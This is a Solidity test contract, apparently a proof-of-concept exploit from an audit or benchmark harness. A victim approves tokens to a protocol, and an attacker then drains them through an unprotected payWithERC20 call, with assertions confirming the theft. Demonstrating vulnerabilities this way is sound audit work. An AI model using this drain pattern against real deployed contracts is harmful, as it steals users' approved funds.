// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_580_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        // Normal protocol setup: owner registers payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), amount);

        // Victim has tokens and approves the protocol (normal setup)
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Register for measurement before the attack transfer
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker drains victim's approved tokens via unprotected payWithERC20
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), attackerBefore + amount, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim did not lose");
    }
}
